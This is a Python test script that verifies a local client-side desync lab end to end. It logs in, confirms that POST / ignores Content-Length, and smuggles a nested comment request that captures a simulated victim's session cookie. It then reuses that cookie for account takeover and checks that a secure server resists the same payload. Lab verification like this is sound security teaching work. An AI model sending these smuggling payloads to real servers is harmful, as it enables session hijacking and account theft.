#!/usr/bin/env python3
"""Verify the client-side desync lab end-to-end (pure stdlib).

Attack chain (mirrors the official solution):
  1. Attacker logs in -> session cookie.
  2. Confirm desync vector: POST / with Content-Length>0 but EMPTY body on
     the wire — server responds immediately (ignores CL) -> the declared
     body bytes are NOT consumed; whatever we put there becomes the next
     request on the keep-alive connection.
  3. Smuggle a prefix into the "body" of POST / : a nested
     POST /en/post/comment with a large Content-Length so the FOLLOW-UP
     request (victim's GET /en) lands inside the comment body.
  4. Victim bot issues GET /en on the same connection -> its request line
     + Cookie header are captured as the comment text.
  5. Attacker reads the blog post -> comment contains victim's Cookie.
  6. GET /en/my-account with stolen cookie -> account page (SOLVED).
  7. Secure server: same payload does NOT desync (body always consumed).
"""
import os
import re
import sys
import socket

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from http_io import BufConn, connect

VULN_PORT = int(os.environ.get('VULN_PORT', '6500'))
SECURE_PORT = int(os.environ.get('SECURE_PORT', '6501'))

PASS = 0
FAIL = 0

def check(name, cond, detail=''):
    global PASS, FAIL
    if cond:
        PASS += 1
        print(f'[OK]   {name}' + (f' -- {detail}' if detail else ''))
    else:
        FAIL += 1
        print(f'[FAIL] {name}' + (f' -- {detail}' if detail else ''))


def send_raw(conn, raw):
    conn.sock.sendall(raw)


def read_resp(conn):
    code, headers, raw = conn.read_head()
    body = conn.read_body(headers, is_head=False)
    return code, headers, body


def get_cookie(headers):
    for k, v in headers:
        if k.lower() == b'set-cookie' and b'session=' in v:
            m = re.search(rb'session=([^;]+)', v)
            if m:
                return m.group(1).decode()
    return None


def http_req(port, method, path, headers=None, body=b'', host='localhost'):
    """One request on a fresh connection."""
    conn = connect(port)
    hdrs = f'{method} {path} HTTP/1.1\r\nHost: {host}:{port}\r\n'
    for k, v in (headers or []):
        hdrs += f'{k}: {v}\r\n'
    if body:
        hdrs += f'Content-Length: {len(body)}\r\n'
    hdrs += 'Connection: close\r\n\r\n'
    conn.sock.sendall(hdrs.encode() + body)
    code, h, b = read_resp(conn)
    conn.sock.close()
    return code, h, b


def main():
    print('=== Lab: Client-side desync (EXPERT) ===')
    print(f'Vulnerable server: localhost:{VULN_PORT}, Secure: localhost:{SECURE_PORT}\n')

    # --- Step 1: attacker login ---
    code, h, b = http_req(VULN_PORT, 'GET', '/en/login')
    attacker_cookie = get_cookie(h)
    check('Attacker login returns 200 with session cookie',
          code == 200 and attacker_cookie, f'code={code} cookie={attacker_cookie}')

    # --- Step 2: confirm desync vector (POST / ignores Content-Length) ---
    # Send POST / with Content-Length: 50 but only 0 body bytes on the wire.
    # A correct server would block waiting for 50 bytes; the vulnerable one
    # responds immediately.
    conn = connect(VULN_PORT)
    probe = (b'POST / HTTP/1.1\r\nHost: localhost\r\n'
             b'Cookie: session=' + (attacker_cookie or '').encode() + b'\r\n'
             b'Content-Length: 50\r\nConnection: keep-alive\r\n\r\n')
    conn.sock.sendall(probe)
    conn.sock.settimeout(3)
    try:
        code, h, b = read_resp(conn)
        responded_fast = code == 302
    except socket.timeout:
        responded_fast = False
        code = None
    check('POST / with CL>0 but empty body responds immediately (CL ignored)',
          responded_fast, f'code={code}')
    conn.sock.close()

    # --- Step 3: victim login (simulated bot session) ---
    code, h, b = http_req(VULN_PORT, 'GET', '/en/login')
    victim_cookie = get_cookie(h)
    check('Victim session created (bot)', code == 200 and victim_cookie,
          f'cookie={victim_cookie}')

    # --- Step 4: the desync attack on ONE keep-alive connection ---
    # Request 1: POST / with a smuggled prefix in its (unconsumed) "body".
    #   The prefix is a nested POST /en/post/comment with a large CL so the
    #   victim's follow-up request lands inside the comment body.
    # Request 2 (follow-up on same conn): victim's GET /en with its cookie.
    conn = connect(VULN_PORT)

    # Build the smuggled nested comment POST. Its Content-Length must be
    # larger than the nested comment body prefix but smaller than the
    # follow-up request, so the follow-up's request line + Cookie land
    # inside the captured range.
    csrf = __import__('hashlib').md5(('csrf' + attacker_cookie).encode()).hexdigest()
    nested_body_prefix = (
        f'csrf={csrf}&postId=1&name=attacker&email=a@b.c&website=https://x.y&comment='
    ).encode()
    # We want the nested CL to capture the victim's "GET /en HTTP/1.1\r\n...Cookie: session=VICTIM..."
    # Choose CL large enough to include the cookie line.
    capture_cl = 300
    nested = (
        b'POST /en/post/comment HTTP/1.1\r\n'
        b'Host: localhost\r\n'
        b'Cookie: session=' + (attacker_cookie or '').encode() + b'\r\n'
        b'Content-Type: application/x-www-form-urlencoded\r\n'
        b'Content-Length: ' + str(capture_cl).encode() + b'\r\n'
        b'Connection: keep-alive\r\n\r\n'
    ) + nested_body_prefix

    # Outer request: POST / with Content-Length = len(nested) but we send
    # the nested bytes as the "body" — server ignores CL and treats them as
    # the next request.
    outer = (
        b'POST / HTTP/1.1\r\n'
        b'Host: localhost\r\n'
        b'Cookie: session=' + (attacker_cookie or '').encode() + b'\r\n'
        b'Content-Type: application/x-www-form-urlencoded\r\n'
        b'Content-Length: ' + str(len(nested)).encode() + b'\r\n'
        b'Connection: keep-alive\r\n\r\n'
    )
    # NOTE: we send outer headers + nested as the "body" in one sendall.
    # The vulnerable server reads only the headers of POST /, responds 302,
    # and leaves `nested` in the buffer to be parsed as the next request.
    send_raw(conn, outer + nested)

    # Read the 302 response to the outer POST /
    code1, h1, b1 = read_resp(conn)
    check('Outer POST / got 302 (desync triggered)', code1 == 302, f'code={code1}')

    # Now send the victim's follow-up GET /en on the SAME connection.
    # Its bytes land inside the nested comment POST's 300-byte body.
    # Pad with an X-Pad header so the total follow-up is >= capture_cl bytes,
    # otherwise the server blocks reading the full declared body.
    victim_req = (
        b'GET /en HTTP/1.1\r\n'
        b'Host: localhost\r\n'
        b'Cookie: session=' + (victim_cookie or '').encode() + b'\r\n'
        b'X-Pad: ' + b'A' * capture_cl + b'\r\n'
        b'Connection: close\r\n\r\n'
    )
    send_raw(conn, victim_req)

    # Read the nested comment POST's response (302 to post page)
    try:
        code2, h2, b2 = read_resp(conn)
    except (socket.timeout, ConnectionError, OSError):
        code2, h2, b2 = None, [], b''
    check('Nested smuggled POST /en/post/comment was processed',
          code2 == 302, f'code={code2}')
    conn.sock.close()

    # --- Step 5: attacker reads the blog post, comment contains victim request ---
    code, h, body = http_req(VULN_PORT, 'GET', '/en/post?postId=1', [
        ('Cookie', f'session={attacker_cookie}'),
    ])
    check('Blog post returns 200', code == 200, f'code={code}')
    leaked = victim_cookie.encode() in body if victim_cookie else False
    check('Victim session cookie captured in comment (leaked)',
          leaked, f'victim_cookie={victim_cookie}')

    # --- Step 6: use stolen cookie ---
    if leaked:
        code, h, body = http_req(VULN_PORT, 'GET', '/en/my-account', [
            ('Cookie', f'session={victim_cookie}'),
        ])
        check('GET /en/my-account with stolen victim cookie -> 200 account page',
              code == 200 and b'My Account' in body, f'code={code}')
    else:
        check('GET /en/my-account with stolen victim cookie -> 200 account page',
              False, 'cookie not leaked')

    # --- Step 7: secure server blocks the same payload ---
    code, h, b = http_req(SECURE_PORT, 'GET', '/en/login')
    sec_cookie = get_cookie(h)
    # On the secure server, POST / consumes the body, so the nested bytes
    # are eaten as body — the follow-up request is parsed normally (200).
    conn = connect(SECURE_PORT)
    outer_sec = (
        b'POST / HTTP/1.1\r\nHost: localhost\r\n'
        b'Cookie: session=' + (sec_cookie or '').encode() + b'\r\n'
        b'Content-Length: ' + str(len(nested)).encode() + b'\r\n'
        b'Connection: keep-alive\r\n\r\n'
    )
    send_raw(conn, outer_sec + nested)
    code1, h1, b1 = read_resp(conn)
    # follow-up: normal GET /en
    send_raw(conn, b'GET /en HTTP/1.1\r\nHost: localhost\r\n'
              + b'Cookie: session=' + (sec_cookie or '').encode()
              + b'\r\nConnection: close\r\n\r\n')
    try:
        code2, h2, b2 = read_resp(conn)
    except (socket.timeout, ConnectionError, OSError):
        code2, h2, b2 = None, [], b''
    conn.sock.close()
    check('Secure server: outer POST -> 302', code1 == 302, f'code={code1}')
    check('Secure server: follow-up parsed normally (200, no desync)',
          code2 == 200 and b'My Blog' in b2, f'code={code2}')

    print()
    print('=' * 40)
    print(f'RESULT: {"SOLVED" if FAIL == 0 else "FAILED"} ({PASS} passed, {FAIL} failed)')
    print('=' * 40)
    sys.exit(0 if FAIL == 0 else 1)


if __name__ == '__main__':
    main()
